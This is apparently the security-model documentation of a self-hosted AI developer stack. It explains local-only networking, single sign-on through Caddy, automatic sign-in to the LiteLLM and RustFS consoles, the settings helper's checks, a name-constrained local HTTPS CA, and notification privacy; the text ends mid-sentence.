# Security model

Back to the [README](../README.md#security-model).

## What stays local

- Every host port binds to `127.0.0.1`. The stack's containers share one private Docker network; a few have networks
  of their own instead (speech-to-text, the built-in SearXNG, the browser terminal and the Code page: below).
- With an access key, AWS credentials reach only the `litellm` container (and throwaway `aws-cli` containers
  during setup). They are never passed on a command line. With an EC2 instance role (`AWS_AUTH=instance-role`)
  no key exists, but every container on the VM can fetch the role's temporary credentials from the metadata
  service (hop limit 2); `docs/cloud-vm.md` › *Keeping the role's credentials to LiteLLM* shows how to firewall
  that. The role is only ever used on a machine whose firmware says EC2. Every secret lives in `.env` (mode 600, never committed).
- The `stt` container (Bedrock speech-to-text, only while `STT_PROVIDER=bedrock`) holds no AWS credentials and
  no key of its own: it forwards the caller's LiteLLM key (Open WebUI's), so LiteLLM checks it and books the
  spend on it. Its only network is an **internal** Docker network (`stt`) shared with LiteLLM and Caddy: no
  internet access and no published port. Open WebUI and the web app reach it only through Caddy's internal
  `:8090` site (not published; it removes `X-Portal-*` and cookies and passes two paths), a one-way hop: the
  stt container cannot reach Open WebUI (see the next point) or the web app directly. It can reach Caddy's main
  listener, where it is treated like a browser on this computer: every site there needs a web app session, and
  the identity headers it might send are removed. On Linux, a container on an internal network can still reach
  the host through the network's gateway address, so services on your computer that listen on `0.0.0.0` are
  reachable from it (Docker Desktop on macOS has no such path). It runs as an unprivileged user with
  a read-only file system, no capabilities, `no-new-privileges`, an in-memory `/tmp` and memory/process
  limits, three requests at a time; upload limits count the bytes actually received (25 MB; other form fields
  64 KB). It accepts only audio formats it recognizes by their first bytes (WebM, Ogg, MP4, WAV, MP3, AAC,
  FLAC; 10 minutes at most) and runs ffmpeg without a shell, with the demuxer forced to that format, local
  files only (`-protocol_whitelist file`), only the audio decoders recordings need (`-codec_whitelist`), and a
  timeout (ffmpeg is also killed when a request is cancelled). Each recording is deleted right after the
  request; no audio or transcripts are logged. ffmpeg comes from Alpine's repository: the image build passes
  the ISO week (`APK_REFRESH`), so the ffmpeg layer is reinstalled at most weekly at setup / `./stack update`,
  with Alpine's security fixes; offline, the previous week's layer is reused.
- **Open WebUI trusts `X-Portal-User` from any container that can reach it** (that is how the web app's login
  reaches it, `WEBUI_AUTH_TRUSTED_EMAIL_HEADER`): whoever can send it a request on its network can act as any
  user, including the admin. Browsers only reach it through Caddy, which deletes a client-sent header and sets
  it only for a valid web app session. The containers that share its network (`default`) are Caddy, the web app,
  LiteLLM, Postgres, RustFS and shared-mcp — all part of the stack. The stt container (ffmpeg parsing untrusted
  audio), the built-in SearXNG (parsing search engines' pages) and the Tailscale sidecar do not.
- Open WebUI's only model connection is LiteLLM. Ollama, web search and community sharing are off.
  `OFFLINE_MODE` is on (no Hugging Face downloads, no update check) and telemetry is off.
- LiteLLM uses its **bundled** price map (no runtime fetch from GitHub); our prices override it. LiteLLM's
  breached-password check (a haveibeenpwned.com lookup) is off. Its public model hub (a model list for visitors
  who are not signed in) is declared off in the config (`enable_public_model_hub: false`); its switch in Admin is read-only.
- LiteLLM does **not** store prompt or response text, only metadata and spend. To store it, set
  `LITELLM_STORE_PROMPTS=true` (Settings → Account & security, or `./stack config set LITELLM_STORE_PROMPTS`). Spend logs are kept for 90 days (LiteLLM's
  built-in cleanup job, `maximum_spend_logs_retention_period`).
- The web app's daily update check asks GitHub's public releases API for the project's recent releases, one request
  (unauthenticated, https only, answers capped at 2 MB, release notes shown as plain text; no redirect followed but
  one: GitHub's for the project's renamed repository — the same host, the same request, the project's repository
  under its other name (owner and name in any ASCII case) or `api.github.com/repositories/<its numeric id>`, pinned
  in the code; release links are kept only when they stay inside the repository: no `.` or `..` segment);
  opening Home asks again when the last check is more than 3 hours old (at most every 15 minutes), and so does a
  click on **Check for updates** (`POST /api/update/check`: a session, `X-Requested-With` and the web app's own Origin;
  at most every 30 seconds and 20 times an hour, one check at a time, not within an hour of GitHub refusing one —
  sooner when its rate limit says so). It
  sends nothing about your install; `UPDATE_CHECK=false` turns the daily and Home checks off (a click still asks).
- `devos-claude` sets `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1`, so Bedrock sessions send no telemetry,
  error reports or update checks. Plain `claude` is not affected and follows Claude Code's own settings.

## How the single login works

Caddy is the only thing that publishes a browser UI, on `127.0.0.1` only. Before every request to any of the
four host names it asks the web app whether the `bn_session` cookie is valid (Caddy `forward_auth`). Without a
session you get the login page.

- The cookie is signed with `PORTAL_SECRET`, `HttpOnly`, `SameSite=Strict`, scoped to the web app host name and
  its subdomains, and valid for 30 days; it is never passed on to the apps.
- Open WebUI signs you in from an `X-Portal-User` header that only Caddy sets, after the web app confirmed the
  session; any `X-Portal-User` a client sends is deleted first, and Open WebUI publishes no port, so the header
  can't be forged.
- The login form only accepts a POST from the web app itself, sends you back only to a web app address (no open
  redirect), checks the password against `PORTAL_PASSWORD_HASH` (PBKDF2-HMAC-SHA256, 600,000 rounds, written by
  `./stack` from `PORTAL_PASSWORD`; the web app never receives the password itself) with a constant-time compare,
  and slows down after five wrong attempts; a login body over 8 KB is refused (Caddy caps it at 16 KB before it
  reaches the web app). A session carries a fingerprint of that hash, so a new password ends every session.
- **Sign out** on Home ends every session, and that survives a restart of the web app: the time of the last
  sign-out is kept in the small `portal-state` volume (the web app's only writable storage besides `/tmp`, the
  price files in `litellm/prices/` and the update check's answer in `.state/update-check/`).
- Chat, Admin and Files may be framed only by the web app (`Content-Security-Policy: frame-ancestors
  <portal>`); the web app can't be framed at all. Host names other than the four answer 404: the web app's "not an
  address of DevOS ADE" page, which links to the web app (Caddyfile `unknown_host`). Every page load under such a name
  — any path, any query — is rewritten to that one page (`/auth/unknown-host`), so none reaches another route of the
  web app; no cookie, `Authorization` or sign-in header is passed on, no proxy secret is added, and nothing the web app
  sets comes back. The page shows nothing of the request (a DNS-rebinding page names itself), has no script
  (`default-src 'none'`, styles, fonts and images from itself only, `frame-ancestors 'none'`, `no-store`), and gets
  the sign-in page's public style sheets, fonts and logo under that name — the same files, by name, as before login;
  any other method is 405. A DNS-rebinding page gets nothing of the stack: a fixed page and public files.
- A web app page that is not there is a 404 page of the same design, with Go to Home and Search, and the same
  policy; nothing of the address is shown back. A request that is not a page load keeps a plain `Not Found`.
- The sign-in page's **Show** button (`static/login.js`, public like the page: it only switches the field between
  hidden and shown, and back to hidden as the form posts) and its hint: the command that prints the password,
  `./stack password --show`, with the install's folder and project on this computer only; never a `.env` path, and
  nothing of the install over remote access. A wrong password says only that.
- Open WebUI answers cross-origin requests only from Chat's own origin (`CORS_ALLOW_ORIGIN`: `CHAT_ORIGIN`, which
  `./stack` writes like `PORTAL_ORIGIN`, and the remote chat host while remote access is on). Its default, `*`, is
  answered with credentials allowed for any `Origin`: a page on another of the web app's hosts — the terminal's
  among them — could otherwise have read your chats with your cookies.
- Admin and Files sign you in from the web app session too (next section). Their own sign-ins, folded away under
  **Credentials** on Home, come from the web app's API with copy buttons; the values never appear in the page source.

## Automatic sign-in to Admin and Files

LiteLLM's UI and RustFS's console cannot take a trusted header the way Open WebUI does, so the web app signs in to
them for you, server-side, with the sign-ins it already holds (`LITELLM_UI_USER` / `LITELLM_UI_PASSWORD`, and
`RUSTFS_ACCESS_KEY` / `RUSTFS_SECRET_KEY`), and hands the app's own session to your browser on that app's own host
name (`portal/portal/appsso.py`).

Why not OIDC: LiteLLM 1.105.0's generic SSO refuses to sign anyone in once there are more than five users without an
Enterprise license, and would make the web app an identity provider (signing keys, discovery, a token endpoint) for
one person; RustFS's OIDC hands the console its credentials in the URL fragment, which stays in the browser's
history. Each app's own sign-in call already yields exactly the session its UI uses, so the web app makes that call
and delivers the result.

- **When.** Caddy's check (`/auth/verify`) acts on page loads only (`Sec-Fetch-Mode: navigate`; a browser that sends
  no `Sec-Fetch-*` headers is never handed off and gets the app's own form — `Accept: text/html` counts only for
  the redirect to the web app's login); a script's requests are never redirected. Admin: a page under `/ui` with
  no LiteLLM session in the browser (its `token` cookie), or one handed out for an earlier web app session or other
  credentials, or LiteLLM's sign-in page — except right after LiteLLM's own Logout: a page load started by LiteLLM's
  own page (`Sec-Fetch-Site: same-origin`) without its `token` cookie but with a valid marker that has more than an
  hour left goes to its form (`/ui/login/?sso=off`) instead. (Its Logout goes there itself once its UI has fetched
  `PROXY_LOGOUT_URL`; before that, it reloads the page it is on. In the marker's last hour such a load is signed in
  again: a browser clock that runs fast makes LiteLLM's own expiry check end its session early, the same way.)
  Opening Admin again is a load by the web app, a link or the address bar, and signs in as before; a browser reload of
  an Admin window may count as LiteLLM's own (its form then: reopen Admin from the web app). Which session and
  credentials an Admin session came from is in a signed
  `bn_sso` marker (`HttpOnly`, `SameSite=Strict`, host-only), bound to the web app session's start, the Tailscale
  login and a keyed fingerprint of the credentials, so a new sign-in, a new LiteLLM password or a regenerated
  RustFS pair takes effect at the next page load. Files: every console page load, because the console keeps its
  session in `localStorage`, which no server sees (its own Logout clears it, and it goes back to its form without
  asking the server). Such a page load is redirected to `/.bn/sso?next=<path>` on the same host, which Caddy routes to
  the web app after its session check (no session: the web app's login). For Files that first page checks the
  browser's own credentials, in the browser: if they carry the mark of this web app session and key pair (an HMAC kept
  next to them) and are good for ten more minutes, it opens the console; only otherwise does it ask for new ones
  (`?mint=1`). Its next page load passes on a `bn_sso_pass` cookie that lasts 15 seconds.
- **What.** `/auth/app-sso` answers `GET` only (a `HEAD` gets 405) and checks the session, the Tailscale login, and
  that the request is a page load from this site in a browser that says so: `Sec-Fetch-Site` same-origin, same-site
  or none, `Sec-Fetch-Mode: navigate`, `Sec-Fetch-Dest` a document or frame. A script's `fetch`, an `<img>` or
  `<script>`, another site's link, or a browser that sends no `Sec-Fetch-*` headers (current Chrome, Edge, Firefox
  and Safari all do) gets 403 with the way to the app's own form. Then:
  - Admin: `POST litellm:4000/v2/login`, the call LiteLLM's own form makes (it creates a UI session key for 24
    hours, `LITELLM_UI_SESSION_DURATION`, in LiteLLM's `litellm-dashboard` team), and a 303 to the page with the
    session as LiteLLM's own `token` cookie: host-only (no `Domain`), `Path=/`, `SameSite=Lax`, `Secure` on the
    remote site, expiring with the session, and not `HttpOnly` because LiteLLM's dashboard reads it from its script
    (LiteLLM sets it the same way). Caddy never passes that cookie on to LiteLLM: the dashboard sends the session as
    `Authorization` itself, but LiteLLM 1.105 also accepts the cookie as a credential on a few browser routes (MCP
    OAuth's `authorize`/`token`, BYOK sessions), which a page on another of the web app's hosts could drive with your
    cookies. The cost: those LiteLLM browser-redirect flows, which DevOS ADE does not use, need an
    `Authorization` header. The web app's own HTTP client keeps no cookies, so the cookie LiteLLM sets on its
    `/v2/login` answer goes nowhere.
  - Files: STS `AssumeRole` on `rustfs:9000`, signed (SigV4) with the key pair — the call the console makes — for
    12-hour temporary credentials with the root pair's rights, and a `no-store` page on the files host whose only
    script (allowed by its hash under `default-src 'none'`) writes them where the console keeps its own
    (`localStorage["auth.credentials"]`) with the mark, and opens the console page. The credentials exist only in that
    page's body. RustFS keeps a small identity record per pair (`.rustfs.sys/config/iam/sts/<id>/identity.json` in
    the data volume) and drops it after it expires; because of the check above, there is a new pair only when this
    browser has none from this web app session and key pair.
  - Nothing secret is ever in a URL (only `next=<path>`, which must stay inside the app, never be its sign-in page,
    and read the same once normalised: no `//`, `\`, `.` or `..`), a `Referer` (`no-referrer`) or the log.
- **Stored files are inert on the files host.** That host also answers RustFS's S3 API (the console signs its
  requests for this name), so a stored HTML or SVG file opened there would run on the console's origin, next to the
  credentials it keeps. Everything there but the console and the web app's own `/.bn/` pages is sent with
  `Content-Security-Policy:
  sandbox; default-src 'none'; frame-ancestors <portal>` and `X-Content-Type-Options: nosniff`: no scripts, an
  origin of its own, framed only by the web app. Downloads and the console's own requests are unaffected. The shared
  MCP server stores `.html`, `.svg`, `.xml` and similar files as `text/plain` as well.
- **Limits.** At most 20 sign-ins a minute per web app session (its start and Tailscale login, so one browser in a
  loop never holds up another). One that comes back to the same host five times within seconds (a refused cookie,
  blocked site data, an app version the web app does not know) stops with an explanation, as does any refusal
  (LiteLLM or RustFS not running, a password changed inside LiteLLM, a key pair edited by hand): the page says why
  and links the app's own form.
- **Trust.** A browser with a web app session opens Admin and Files as their administrator, which is what it could
  already do with the sign-ins Home shows it. Every request to those hosts, `/.bn/sso` included, passes the
  web app's session check first. The web app used to hold LiteLLM's admin password and the RustFS root pair only to
  show them; it now also signs in with them, from inside the stack.
- **Sign out** ends the web app session everywhere, so every request to the app hosts goes to the login again;
  page loads on Admin and Files are never taken from the browser's cache without that check (Caddy adds
  `Cache-Control: no-cache` where the app sends none, as LiteLLM's UI does). It also deletes every LiteLLM UI session
  key of the Admin user made before it (the `litellm-dashboard` team: the web app's sign-ins and LiteLLM's own form
  alike, found with `/spend/keys` — LiteLLM's `/key/list` leaves them out — and deleted with the master key) — those keys work on LiteLLM's API at
  `127.0.0.1:4000` too. **Sign out other devices** and a new `PORTAL_PASSWORD` (noticed when the web app starts; it
  keeps only a hash of the password fingerprint) do the same, and so does Sign out from a session that ended
  meanwhile (expired, or signed out elsewhere) as long as its cookie is one this web app issued. The time to sweep up
  to is kept in the `portal-state` volume and retried with back-off until LiteLLM has done it, also across a
  restart. LiteLLM itself deletes expired UI keys once a day (`LITELLM_EXPIRED_UI_SESSION_KEY_CLEANUP_ENABLED`). The
  console's temporary credentials stay in that browser's storage until they expire (up to 12 hours); they are no use
  without a web app session (RustFS publishes no port; its only way in is the files host), and the next sign-in to
  the web app replaces them.
- **The fallback.** `?sso=off` on an app's sign-in page shows its own form (Home → Credentials links it); LiteLLM's
  own Logout goes there (`PROXY_LOGOUT_URL`), RustFS's shows its form by itself. Caddy strips the marker, pass and
  loop cookies before the apps, like the session cookie.
- **Remote access.** The same on the remote app hosts: their session comes from the hand-off (below), the marker,
  pass and loop cookies are `__Host-` cookies, and LiteLLM's `token` cookie is `Secure`.

## Settings

The **Settings** tab shows every key of `.env` and changes the ones listed in
[README › Settings](../README.md#settings). The web app still has no `.env`, no Docker socket and no shell:

- **What the page sees.** `./stack` writes `.state/status/settings.json` (read-only in the web app) whenever `.env`
  changes: plain values as they are, secrets only as *set* with at most a short hint (the last four characters
  of a generated key, the two ends of the AWS key ID, the host of the webhook URL; nothing of a password, the AWS
  secret or the Cloudflare token), each key's description and policy from `catalog/settings.tsv`, for plain keys
  only `.env.example`'s value as their default (Settings › *Changed from default*; secrets are never compared), and
  the SHA-256 of `.env` (`base`). Reveal/Copy returns only what the web app already holds for Home and its own work
  (the Admin and Files sign-ins, the three LiteLLM keys, `SHARED_MCP_TOKEN`), after the password again.
  Where the page shows each key (`catalog/settings-layout.tsv`: sections, *More*, which switch a setting belongs to)
  is presentation only: the web app reads it from its read-only catalog mount, type-checks every field, and nothing in
  it decides what may change, from where, or how — that stays in `catalog/settings.tsv` and the helper.
- **The front door.** A change, a Reveal, a diagnostic and "Sign out other devices" need a session,
  `X-Requested-With`, the web app's own `Origin`, the web app password typed again (wrong ones count toward the
  login's lock-out), and, for a remote session, `REMOTE_ADMIN_ACTIONS=true`. A body over 12 KB is refused (Caddy:
  16 KB). The web app checks each value with the same rules as `./stack` (`portal/portal/settings.py` mirrors
  `lib/settings.sh`; one table of cases tests both) and allows one change every 5 seconds, 30 an hour.
- **A key checked in its form.** Before the password, a provider key typed in Settings is checked by the web app
  (`POST /api/settings/check-key`, `portal/portal/keycheck.py`): its shape by the same rule, then, for OpenRouter,
  Experiential Labs and the speech-to-text providers, the free call `./stack` makes for it — OpenRouter's `GET
  /api/v1/key`, the gateway's `GET /v1/models`, OpenAI's or Groq's `GET /models` — with the key as a Bearer token, to
  that provider's fixed https address (nothing in the request names it), no redirect followed, an answer read up to
  2 MB, within 8 seconds in all. It needs a session, `X-Requested-With` and the web app's own `Origin` (no password:
  nothing changes), follows the remote rule and the key's own (a key that could send data elsewhere: this computer
  only), and runs at most once a second and 60 times an hour. The answer says only accepted, rejected (with where keys
  come from) or no answer; never the provider's words, which may quote the key. The key is not stored or logged, and
  the helper checks it again before anything is saved. Web search keys have no free check (a search costs) and the
  AWS key's needs STS: their forms check the shape only.
- **The request.** For an allowed change the web app writes `.state/requests/cfg-<nonce>.req`: at most 8 KB of
  ASCII lines (`devos-ade-settings 1`, `nonce`, `requested_at`, `base`, `origin local|remote`, `auth`,
  then `set KEY BASE64` or `regen KEY` for 1-20 keys, `end`), mode 640, renamed into place. `regen` asks for a new
  random value that `./stack` makes itself (the RustFS key pair, the shared MCP token): those keys never take a
  value from a request (nor may a request `set` one). `confirm other-aws-account` (the tick in Settings) lets a new
  AWS key of another account through. Diagnostics are `act-<nonce>.json`: one line with one action from a fixed
  list (check-aws, models-recheck, backup, test, report, restart of litellm, open-webui, shared-mcp, stt, rustfs or
  caddy) and the password again (`auth`), which the helper checks like a change's. Requests the helper has not
  taken after 150 seconds (it is not running) are deleted by the web app itself: they carry the password.
- **The helper checks everything again.** It moves the file into its private inbox, reads it without blocking or
    following links (as `latest.txt`: [bounded reads](#the-update-helper)), refuses symlinks, other owners, more
  than 8 KB, any other line, a nonce used before and requests older than 2 minutes; then it deletes the file and
  keeps the values in memory only. No value may hold a control character (a line break could split `.env` or
  reach an app's API), whatever its key. The password in `auth` (a control character never counts: `openssl`
  reads only its first line) must match **the helper's own hash**,
  `.state/helper/portal-password` (600, in a 700 folder no container mounts), which `./stack` writes from `.env`
  — never `PORTAL_PASSWORD_HASH`, which the web app can read. Five wrong passwords in 15 minutes (or 20 in a day)
  stop all settings requests until they age out. Each key must be in its allowlist (`catalog/settings.tsv` in
  the checkout, not something the request says), allowed for the request's origin, and pass its validator. It
  has its own rate limits (changes at least 15 s apart, at most 60 a day; diagnostics 10 s and 60 a day; the
  model re-check at most hourly), separate from update/rollback/clean.
- **Applying.** The helper runs `./stack config apply --stdin --base <hash> --origin local|remote` and pipes
  `set KEY BASE64` lines to it: values never appear in a command line, an environment variable, a file outside
  `.env`, a log or an error message. `config apply` takes the stack lock, validates everything again, refuses a
  request whose `base` no longer matches `.env` ("changed on disk since you opened the page"), runs the live
  checks before anything changes (the AWS key with STS and a free Bedrock check, OpenRouter's and the
  speech-to-text provider's key endpoints, the Experiential Labs gateway's model list, the new owner email not taken
  by another Chat account), keeps the
  old values in memory (`.state/config/pending.env`, 600, holds only the key names until the change ends, so
  `./stack up` notices a change cut short), changes the LiteLLM password or the owner email in LiteLLM and Open WebUI first, writes
  `.env` once, restarts only what changed and checks the result (the paid smoke test only after an AWS key
  change). Any failure puts the previous values back, reverses the changes in LiteLLM and Open WebUI and restarts
  with the old settings — also when `.env` itself could not be written. `./stack up`, `./stack backup` and the
  other commands that write `.env` (`rotate-aws`, `openrouter`, `models --recheck`) take the same lock, so none of
  them undoes a change, or recreates a database under a backup, while it runs (`./stack serve` releases it once
  the stack is up). A subshell never releases its parent's lock or runs its parent's exit hooks. A web app password
  longer than 300 bytes cannot travel in a request: the web app says so (413).
- **Keys that could send data elsewhere** — the AWS key, the OpenRouter key, the Experiential Labs key, the
  speech-to-text provider and key, the alert webhook, web search's backend, keys, gateway and SearXNG URL — are taken
  only from a local session (`origin local`); so is turning `REMOTE_ADMIN_ACTIONS`
  on and changing `TAILSCALE_ALLOWED_LOGIN` (never to blank). `UPDATE_REQUIRE_SIGNED_TAGS` can only be turned on.
  Settings that would protect less move that way only locally, the other way from anywhere: higher budgets and a
  later alert threshold, automatic updates or the daily release check off, storing prompts (`LITELLM_STORE_PROMPTS`
  on), nightly backups off, fewer backups kept, longer sign-ins (compared as they take effect: a value `.env`
  holds that the stack would not use counts as its default). A new AWS key of another
  AWS account (other models, quotas and bill) needs a tick in Settings, or a yes in the terminal.
  Read-only, whatever a request says: hosts and ports, `HELPER_*`, `DEVOS_ADE_*`, `REMOTE_MODE`, the Tailscale
  and Cloudflare keys, and the internal secrets (`PORTAL_SECRET`, `POSTGRES_PASSWORD`, `LITELLM_MASTER_KEY`,
  `LITELLM_SALT_KEY`, `WEBUI_SECRET_KEY`, the LiteLLM keys, `OPENWEBUI_API_KEY`).
- **A web app password change** sends the new password and the hash the web app computed for it; the helper
  accepts the hash only if it matches the new password. The browser that made the change gets a second cookie
  (`bn_session_next`, same scope and flags) signed for the new hash: the running web app rejects it, the restarted
  one accepts it once and swaps it for a normal session. Every other session ends with the restart. Caddy strips
  that cookie before the apps too.
- **The record.** Each change, failure and refusal is one line in `.state/helper/settings-audit.log` (600): time,
  result, `cli` / `portal-local` / `portal-remote`, key names, never a value. Home shows the last change for a
  day.
- **Startup reconcile.** `./stack up`, setup and `./stack restore` check that Chat's owner account and the
  Admin (LiteLLM) sign-in match `.env`; they move the owner's email back — only on the account recorded as the
  owner (`.state/config/owui-owner`, its Open WebUI id), never another admin —, delete an empty `pending` Chat
  account that holds the owner email (what a bare `.env` edit creates), and reset the Admin password from `.env`
  with the master key, or warn. Emails are compared and stored in lowercase, as Open WebUI keeps them.
- **Backups and reports from the web app.** Back up now writes `backups/<time>-portal/` and keeps the newest 5;
  every backup (yours, nightly, before an update) is refused when the disk could not hold it twice. The status
  report (`.state/status/report.txt`, 640) has the secrets of `.env`, emails and logins, tailnet names and AWS
  account numbers removed.

- **Nothing in Settings can stop the helper.** Its settings and diagnostics code runs in a subshell of the helper's
  loop: a failure there (even a bug that exits) is logged and the loop goes on, like everything else in it.
- **Nightly backups** (`BACKUP_NIGHTLY=on`) are run by the helper itself, in its loop, like automatic updates: once
  per night in the three hours from `BACKUP_HOUR` (this computer's clock), `./stack backup --nightly`, which keeps
  the newest `BACKUP_KEEP` of the `-nightly` backups and never removes yours, the update backups or the one a
  rollback needs. With automatic updates on, it uses their window: one backup a night, the update's own when a
  release installs. Not counted in the diagnostics' rate limits; the heartbeat goes on during every job. The backup list Settings shows
  (`.state/status/backups.json`) holds names, kinds, sizes and dates only, never anything inside a backup.

**What a compromised web app container can still do.** It already holds the LiteLLM master key, the RustFS root
pair, the LiteLLM keys and the MCP token, and it sits on the network next to Open WebUI (which trusts the sign-in
header from its peers): it can act as admin of LiteLLM, RustFS and Chat and spend Bedrock money within the
budgets — Settings adds nothing to that. It can no longer read the web app password (only its hash: it would have to
crack PBKDF2 or catch your next sign-in), so it cannot pass the helper's password check, and it cannot read the
AWS key, the Cloudflare token, the speech-to-text key or the Experiential Labs key. It does hold the OpenRouter key (Home shows that
account's credit with it). With your password (caught at a sign-in)
it could make any change a local session may make, including pointing the AWS key, the OpenRouter or
speech-to-text key or the alert webhook at its own accounts, or changing your passwords; each such change is
in the audit log and on Home. It cannot run anything but `./stack config apply` and the listed diagnostics, cannot
change hosts, ports, the helper's own switches or the internal secrets (beyond asking for a new random RustFS pair
or MCP token — it is restarted with them, as it holds the current ones), and cannot restore a backup.

## HTTPS on this computer

With `PORTAL_HTTPS` on (`./stack https on`, or Settings), the web app is served over HTTPS from a certificate authority
made for this install ([advanced](advanced.md#https-for-the-web-app-stack-https) has the commands).

- **The CA can only vouch for your install.** It is an EC P-256 CA with `CA:TRUE, pathlen:0` and a critical *name
  constraint* that permits only `PORTAL_HOST`, the preview domain, the names under each, and any other local host you
  configured (RFC 5280's form, without a leading dot, which every verifier reads). Chrome, Firefox and `openssl` refuse a
  certificate it signs for any other name (`evil.example`, `other.localhost`, `evil-devos-ade.localhost`);
  `tests/test_tls.sh` and the end-to-end check `https-local-portal` assert this. Older reports say macOS' own TLS (Safari,
  `curl`) did not enforce name constraints on a root you added, so the constraint is a second guard, not the only one: the
  CA's key never leaves the host (below), and the CA is only added to a trust store with your own action: the macOS
  password prompt, or your yes to `sudo` on Linux. The prompt shows on the Mac's own screen; from Settings on another
  device nobody may see it, so it is given up after 3 minutes (`TLS_TRUST_WAIT`) and HTTPS stays off.
- **Its key never leaves the host.** `.state/tls/ca.key` is mode 600, is not mounted in any container, and is used only by
  `./stack` to sign the site certificate. Caddy gets the site certificate and its key only: a copy in `.state/tls/serve`
  (mode 644 in a folder under `.state`, which is 700, as the built-in git server's certificate is), mounted read-only.
  The site key can vouch for the install's addresses only and expires within 397 days.
- **The session cookie becomes `Secure`,** and every origin the web app allows (CSP `frame-ancestors`, Chat's CORS, the
  built-in git server's root URL, `wss://` for terminals and the Code page) follows the scheme.
- **Undo.** `./stack https off` (or the Settings switch) removes the CA from the login keychain / NSS database (it asks
  first), deletes `.state/tls` and serves http again. If something went wrong, `security delete-certificate -Z <SHA-1>`
  (macOS) or `certutil -D -d sql:$HOME/.pki/nssdb -n "DevOS ADE local CA (<host>)"` (Linux) removes the trust by hand.

## Activity and search

The web app's notification centre (the bell, `static/activity.js`) and its global search (Ctrl/⌘+K, `static/search.js`)
only read what the web app already has, and **nothing new is sent outside your stack**: nothing goes to a third party,
no push service is used, and there is no new store — the server keeps no list of its own. (Over remote access, what
you type into the search travels from your device to the web app, as every request there does.)

- **What Activity reads.** `GET /api/activity` (a session and `X-Requested-With`, like every `/api/*`) derives its
  items, each time it is asked, from files that exist already, read-only through the same reader as Home (no
  symlinks, size caps, every field type-checked, text capped and control characters dropped; `portal/activity.py`):
  `.state/status/helper-status.json` (the helper's last job), `terminal-job.json` (the last `./stack` command typed
  in a terminal: only its command's words, never its arguments), `code-default.json` (an update nobody watched
  turned the Code page on), the release check's `latest.json` and `version.json`, and the last model check
  (`litellm/probe-results.tsv`). Budgets and failed OpenRouter requests come from `/api/summary`, which Home loads
  anyway (Activity asks it at most every 5 minutes while Home is not shown); Code sessions that wait for you come
  from the Code tab's frame's status message (below). An item carries a place in the web app to go to
  (`#home`, `#settings/<KEY>`, a waiting Code session's `#code/<session id>` — checked on both sides; never a URL).
- **What the browser keeps.** Read, unread and dismissed: `localStorage["bn.activity"]`, this browser only, holding
  item ids and times — never a title or a text (an id names a key alias, a job id, a release tag, a Code session's
  UUID); entries older than 45 days are dropped. A Code page notice kept with the old Home banner's **Keep** stays
  kept (`bn.code.defaultNotice`).
- **Browser notifications** are off until you turn them on in the panel, which asks the browser's permission; then
  only items that appear while a web app tab is open and not focused raise one, at most three at a time, never for
  what was there when the page opened. A notification says **fixed words only** — what kind of thing happened ("A
  Code session needs you", "A job failed", "A DevOS ADE update is available"; for a budget its key's label from
  this stack and the percentage) and "Details in Activity" — never an item's title or text: a Code session's title
  (sandbox text, often the prompt), a job's message, a model name or an error could otherwise show on a lock screen,
  in the system's notification history or on a paired watch. The details stay in the panel, behind the web app's
  sign-in. There is no Web Push: no subscription, no push service, no server-sent notification.
  `sw.js` only handles a click on one (it focuses the web app, and for a Code session that waits hands the page that
  session's place, `#code/<session id>` — checked in both, nothing else taken; with no web app window it opens `/` at
  that place); on Android Chrome, which allows notifications only through a service worker, it shows them.
- **The needs-you banner (phones).** A Code session that waits for you and is unread in Activity is also a banner at
  the top of the web app's other tabs: fixed words, and the session's title as text (sandbox text, like the panel's).
  *Answer* marks it read and opens that session in the Code tab; ✕ marks it read. It is built from Activity's own
  items (the Code tab's checked report), keeps nothing of its own and sends nothing anywhere.
- **The Code tab's frame and the web app** talk by `postMessage`, and each side checks the other's origin *and*
  window: the web app takes messages only from the code host's origin and from its own Code tab's frame
  (`e.source === frame.contentWindow`), the Code page only from the web app origin it was given (`/api/state`'s
  `portal_origin`) and from `window.parent`; each answers to that one origin only (never `"*"`). The messages:
  - Code page → web app `{type: "bn-code-status", pending, busy, bypass, waiting, sessions: [{id, title, state}], git,
    hosts}` (as before: the badge and Home's Continue row); Activity uses the same checked copy (ids that are UUIDs, known
    states, at most 8, titles cut to 120 characters with invisible and direction-changing characters shown as
    `⟨U+…⟩`). `hosts` is how many Git hosts are connected — a number only (0–99, else nothing), never a host's name,
    URL or credential —, which the walkthrough's *Connect a git host* step uses to tick itself off.
  - web app → Code page `{type: "bn-portal-search", id, q}` (id: 1–32 letters and digits; q: at most 64 characters,
    control characters dropped), and back `{type: "bn-code-search", id, sessions: [{id, title}] (≤ 20), files:
    [path] (≤ 30), truncated}`: the session list's own fuzzy match and the @ picker's bounded walk (`/api/fs/find`).
    The web app takes only the answer to its last request, ids that are UUIDs, and workspace-relative file paths
    (no `..`, `.`, empty part, leading `/` or NUL; folders left out), shown as text like the titles.
  - web app → Code page `{type: "bn-portal-open", path}`: the Code page opens that file in its editor only if the path
    passes its own checks (`exactPath` and `cleanPath`, as every open there) — it reads a file of the workspace the
    page can already read; it never runs anything.
  - web app → Code page `{type: "bn-portal-git", dialog}` (Settings › Claude Code › Git hosts, an Activity item, the
    walkthrough's *Open Git hosts* and *Clone a repository*): the Code page opens its Git panel with that dialog, only
    `hosts` or `clone`, empty — nothing else of the message is used, nothing is cloned, added or changed. It is sent
    only to a Code tab whose page has reported since it loaded (so it is unlocked and listening), and asks in place:
    the page is not reloaded, so unsaved edits in its editor stay. Otherwise (not loaded, locked) the web app
    opens `code.<host>/?git=hosts` or `?git=clone` instead, a deep link kept through the unlock (below).
  - web app → Code page `{type: "bn-portal-shown"}` (the Code tab shown again on a phone): the Code page shows the
    session that waits for you, its card in view with no sheet over it — one of its own open sessions, chosen by the
    page; nothing of the message is used. web app → Code page `{type: "bn-portal-session", id}` (Home's Continue
    row, Activity's *Answer*, the banner, search, the web app's `#code/<id>`): the Code page shows or resumes that session as
    its own deep link `?session=` would — a lowercase session id only, else nothing. Both go only to a Code tab whose
    page has reported since it loaded; otherwise the web app loads `code.<host>/?session=<id>`.
  A frame that is locked or not loaded (a browser that never opened Code) answers nothing:
  the search then says where to look instead.
- **Chat conversations** come from Open WebUI's own search API, asked by the web app server (`GET /api/search/chats`):
  it signs in to Open WebUI the way the Chat tab does — `POST /api/v1/auths/signin` with `X-Portal-User: <owner email>`
  on the stack's internal network (Open WebUI trusts that header from the containers on its network; see *What stays
  local*) — and keeps the owner's session token in memory only, for at most an hour (dropped at the first 401; the
  web app's HTTP client keeps no cookies), never logged, never on disk, never sent to the browser. Only the chat's id
